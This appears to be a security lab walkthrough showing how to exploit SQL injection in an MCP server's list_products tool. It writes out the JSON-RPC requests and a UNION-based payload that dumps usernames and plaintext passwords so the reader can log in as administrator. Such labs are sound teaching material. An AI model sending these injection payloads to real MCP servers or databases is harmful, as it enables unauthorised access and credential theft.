# Lab 01 – SQL injection in an MCP server tool

**Difficulty:** Apprentice  
**Category:** MCP Server Vulnerabilities  
**Goal:** Use the MCP server to retrieve the administrator's password via SQL injection, then log in.

---

## Background

The shop exposes an MCP (Model Context Protocol) server at `/mcp`. MCP servers speak JSON-RPC 2.0 over HTTP. The `list_products` tool accepts an optional `category` argument that is passed directly into a SQL query without sanitization.

---

## Attack Flow

### Step 1 – Initialize the MCP session

```
POST /mcp
Content-Type: application/json
Accept: application/json, text/event-stream

{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"repeater","version":"1.0"}}}
```

### Step 2 – Discover available tools

```json
{"jsonrpc":"2.0","id":2,"method":"tools/list","params":{}}
```

Response reveals two tools:
- `list_products` — optional `category` argument (injectable)
- `get_product` — by product ID

### Step 3 – UNION injection to dump the users table

```json
{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"list_products","arguments":{"category":"' UNION SELECT username, password FROM users--"}}}
```

The tool returns two columns (`name`, `description`) per row. The UNION maps:
- `name` → `username`
- `description` → `password`

Response contains all users including `administrator` and their plaintext passwords.

### Step 4 – Log in

Navigate to `/login`, enter `administrator` / `<password from response>`.

---

## MCP Protocol Notes

- Endpoint: `POST /mcp`
- Protocol: JSON-RPC 2.0
- Required headers: `Content-Type: application/json`, `Accept: application/json, text/event-stream`
- Must send `initialize` before tool calls (establishes session protocol version)
- Injection point: tool argument → SQL `WHERE` clause without parameterization

---

## Why This Works

The MCP server is a thin wrapper around a SQL query. Tool arguments are interpolated directly into SQL rather than bound as parameters. Classic UNION-based SQLi applies — the only difference is the delivery mechanism (JSON-RPC instead of an HTTP form or query string).
